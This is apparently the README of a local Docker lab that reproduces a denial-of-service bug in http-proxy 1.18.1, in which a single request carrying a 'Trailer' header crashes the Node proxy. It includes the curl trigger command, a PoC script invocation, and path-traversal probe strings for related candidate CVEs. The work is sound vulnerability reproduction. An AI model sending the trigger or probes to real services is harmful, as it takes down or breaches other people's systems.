# http-proxy 1.18.1 —— CVE-2023-54429 复现环境

最小复现镜像（`role=repro`）：Node.js v22.24.0 + 未打补丁的 **`http-proxy@1.18.1`**（npm 包，`node_modules/http-proxy`）
+ 一个演示后端，组成最小反向代理。客户端的 HTTP 请求只要带一个 `Trailer` 头（且不是 chunked 传输），
`http-proxy` 的 `setupOutgoing()` 会把这个头原样复制到出站请求，Node.js 随即抛
`ERR_HTTP_TRAILER_INVALID`（未捕获）→ 代理进程崩溃退出（退出码 1）。一条请求即可触发，无需认证。

详细报告：`REPORT-CVE-2023-54429.md`（种子）；扩展候选见 `docs/CVE-2023-54429-nvd-candidates.md` 与
各 `REPORT-CVE-<id>.md`。

## 镜像与 tar

- 镜像：`http-proxy:1.18.1`（digest `sha256:1ea77c7b584c5bed895a11666d47c1c811b3b4c436a99679315b3023e34b0f1a`）
- 外部 tar：`/home/wsl/chat/docker_tar/http-proxy_1.18.1.tar`（交付目录之外；`tar_sha256` / `tar_bytes` 以 `MANIFEST.json` 为准）
- 校验与导入：

```bash
sha256sum /home/wsl/chat/docker_tar/http-proxy_1.18.1.tar   # 与 MANIFEST.json 的 image.tar_sha256 比对
docker load -i /home/wsl/chat/docker_tar/http-proxy_1.18.1.tar
docker images | grep http-proxy                             # 应见 http-proxy:1.18.1
```

## 镜像瘦身审计摘要

- profile：`repro-rebuild`（允许重建瘦身）
- before_bytes：228966038（单阶段构建：node:22-slim 底座 + 最终层里 `npm install`，保留 npm/corepack/node 头文件/完整包源码）
- after_bytes：130206308（多阶段 + `scratch` 运行时：只带 `node` 二进制与其共享库 + 离线 tarball 装配的 node_modules）
- methods：`multi-stage-build`、`scratch-runtime-base`、`drop-npm-corepack-node-headers`、
  `pinned-offline-tarball-deps`、`prune-package-tests-docs`、`copy-chown-no-extra-layer`
- 瘦身后已在最终镜像（同一 digest）上重跑 `repro-verify.sh`，`slimming.verified_digest` = 镜像 digest

## 启动

```bash
# 固定宿主端口（只绑 127.0.0.1）：
docker run -d --name hp-cve-54429-env -p 127.0.0.1:19033:8080 http-proxy:1.18.1
docker port hp-cve-54429-env

# 或者用随机端口（-P 每次重新分配宿主端口，必须现查）：
docker run -itdP --name hp-cve-54429 http-proxy:1.18.1
docker port hp-cve-54429 8080/tcp
```

- 容器内 `8080` = http-proxy 代理（`createProxyServer({ target: 'http://127.0.0.1:8181' })` + `proxy.web(req, res)`）
- 容器内 `127.0.0.1:8181` = 演示后端（只在容器内，返回 `Backend OK` 页面）
- `/healthz`（回 `ok http-proxy 1.18.1 pid=<进程 pid>`）与 `/pid` 由同一进程直接应答，不转发
- 容器 PID 1 是 `node /app/supervisor.js`：`server.js` 崩溃退出后 0.5s 自动重启（scratch 底座没有 shell）。
  **真实部署没有这个 supervisor，进程崩了就是服务消失**；这里加它只是为了能反复复跑，并让崩溃表现为
  `/healthz` 的 pid 变化
- 镜像内无任何默认凭据/账号（纯 HTTP 代理，无认证），也无需任何特权：
  不使用 `--privileged` / `--cap-add` / `--device` / `--network host`
- 无 root 用户（`USER 1000:1000`），容器内不写盘

## 一键验证

```bash
cd /home/wsl/chat/http-proxy_1.18.1
KIT=/home/wsl/yixuan_skills/vul/kit
P=$(docker port hp-cve-54429-env 8080/tcp | head -1 | sed 's/.*://')   # 若用 -p 127.0.0.1:19033:8080 则 P=19033
curl -s --noproxy '*' http://127.0.0.1:$P/healthz     # ok http-proxy 1.18.1 pid=<N>
curl -s --noproxy '*' http://127.0.0.1:$P/             # 200，Backend OK 页面

# 触发崩溃（对照：先记 pid）
curl -s --noproxy '*' http://127.0.0.1:$P/healthz
curl -s --noproxy '*' -H 'Trailer: X-Checksum' --max-time 5 http://127.0.0.1:$P/   # 空响应（curl 退出码 52）
sleep 1; curl -s --noproxy '*' http://127.0.0.1:$P/healthz   # pid 已变化（进程崩过并被重启）
docker logs hp-cve-54429-env 2>&1 | tail -20                 # 可见 ERR_HTTP_TRAILER_INVALID 崩溃栈

# 完整 PoC / 抓包验证
REPRO_NONCE=RV-localcheck1 python3 poc/cve-2023-54429.py --target 127.0.0.1:$P
bash "$KIT/scripts/repro-verify.sh" poc/cve-2023-54429.py --target 127.0.0.1:$P \
     --cve CVE-2023-54429 --capture-port $P --update-manifest [--force]
```

## 已知现象

- 启动日志有 `DeprecationWarning: The util._extend API is deprecated`（http-proxy 1.18.1 用 `util._extend`），不影响功能。
- 触发崩溃的那条请求**没有任何 HTTP 响应**（连接被重置/对端关闭），这是预期现象（崩溃发生时机在收到请求之后）。
- 崩溃后的 ~0.5–1 秒内 `/healthz` 会连接被重置，随后进程被 supervisor 重新拉起（pid 变化）。
- 若在同一条 keep-alive 连接上连续发请求，触发后该连接也会直接断开。
- `curl` 访问宿主映射端口务必带 `--noproxy '*'`，否则可能被全局 HTTP 代理劫持而超时。

## 安全声明

- 该镜像只用于本地漏洞复现与教学，**严禁暴露到公网或不可信网络**：代理无认证，且一条请求即可让进程崩溃。
- 默认用 `-p 127.0.0.1:<端口>:8080` 只绑本机回环；若使用 `-P` 会把端口发布到宿主所有接口，请自行加防火墙或改绑 `127.0.0.1`。
- 不要在共享/生产宿主上以该镜像对外提供服务。

## 边界（这个环境不展示什么）

- 只演示 web 反向代理路径（`proxy.web()`）；WebSocket、`options.forward`、`followRedirects` 未覆盖。
- 只在 Node.js v22.24.0 + `http-proxy@1.18.1` 上验证；其他 Node 版本/其他 http-proxy 版本未验证。
- 若应用层对 `proxy.web()` 做了 try/catch，则不会崩（本镜像故意不捕获，对应典型用法）。
- 扩展检索命中的 4 条候选（`@fastify/http-proxy`、`@fastify/reply-from`、Perl `Mojo::OAuth2::Tokens`）与种子不是同一产品，
  在本环境**不具备复现前提**，结论均为 `UNVERIFIED`（见各自 `REPORT-CVE-<id>.md` 与候选文档）。
- 扩展检索把“种子无 CPE 时按关键词降级匹配”的情况写进了候选文档头部（NVD 不可达、CVE.org 种子详情超时）。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2023-54429 | PASS | 80 | evidence/CVE-2023-54429.pcap | poc/cve-2023-54429.py | REPORT-CVE-2023-54429.md | http-proxy 1.18.1: single GET / with 'Trailer: X-Checksum' (no chunked TE) killed the Node.js proxy process (pid 53 -> 61, supervisor restart); controls: plain GET / HTTP 200 Backend OK, chunked+Trailer HTTP 200, pid stayed 53 before trigger; restarted proxy serves HTTP 200 again; nonce=RV-938a857bb2a00b70abf33fec |
| CVE-2026-85124 | UNVERIFIED | - | - | poc/cve-2026-85124.py | REPORT-CVE-2026-85124.md | candidate CVE-2026-85124 is @fastify/http-proxy (<11.6.2) prefix/rewritePrefix backslash dot-segment path traversal (CWE-22); this environment runs node http-proxy@1.18.1 ('ok http-proxy 1.18.1 pid=61') with no prefix/rewritePrefix option and a single demo backend, so there is no hidden upstream boundary to escape; backslash / %5c / forward-slash probes were all forwarded verbatim to the same backend (raw-backslash:200 OK:echoed=/api/../../internal-admin; pct-encoded-backslash:200 OK:echoed=/api/%2e%2e%5c%2e%2e%5cinternal-admin; forward-slash:200 OK:echoed=/api/../../internal-admin); not reproducible here; nonce=RV-f9f2b7cbf2758a7bf6537db6 |
| CVE-2026-16117 | UNVERIFIED | - | - | poc/cve-2026-16117.py | REPORT-CVE-2026-16117.md | candidate CVE-2026-16117 is @fastify/http-proxy (<=11.5.0) URL-encoded prefix rewrite bypass; this environment runs node http-proxy@1.18.1 ('ok http-proxy 1.18.1 pid=61') which has no prefix/rewritePrefix feature at all, so there is no prefix-rewrite boundary to bypass; /api/x, /%61pi/x and /api%2fx were all forwarded verbatim to the same demo backend (plain-prefix:200 OK:echoed=/api/x; pct-encoded-first-letter:200 OK:echoed=/%61pi/x; double-encoded:200 OK:echoed=/api%2fx); not reproducible here; nonce=RV-e48e33e6aa1700fb0c7d80b8 |
| CVE-2026-33805 | UNVERIFIED | - | - | poc/cve-2026-33805.py | REPORT-CVE-2026-33805.md | candidate CVE-2026-33805 is @fastify/reply-from <=12.6.1 / @fastify/http-proxy <=11.4.3 Connection-header stripping of proxy-added headers (requires rewriteRequestHeaders); this environment runs node http-proxy@1.18.1 ('ok http-proxy 1.18.1 pid=61') with xfwd disabled and no proxy-added headers, and the demo backend does not echo upstream request headers, so header stripping is not observable here; Connection-header probe -> HTTP HTTP/1.1 200 OK without crash; not reproducible here; nonce=RV-e981e6eee7e9bdd5cc60a1d2 |
| CVE-2026-145688 | UNVERIFIED | - | - | poc/cve-2026-145688.py | REPORT-CVE-2026-145688.md | candidate CVE-2026-145688 is a Perl Mojo::OAuth2::Tokens (<0.002) token leak to HTTP proxies via CONNECT; this environment is a Node.js node http-proxy@1.18.1 reverse proxy ('ok http-proxy 1.18.1 pid=61') with no Perl/OAuth components; CONNECT probe got no tunnel response (bytes=0), /oauth/token is just proxied to the demo backend (HTTP 200); not reproducible here; nonce=RV-9482cc798a99aff44bff9732 |

总计 5 条：PASS=1 FAIL=0 UNVERIFIED=4
<!-- STATUS:END -->
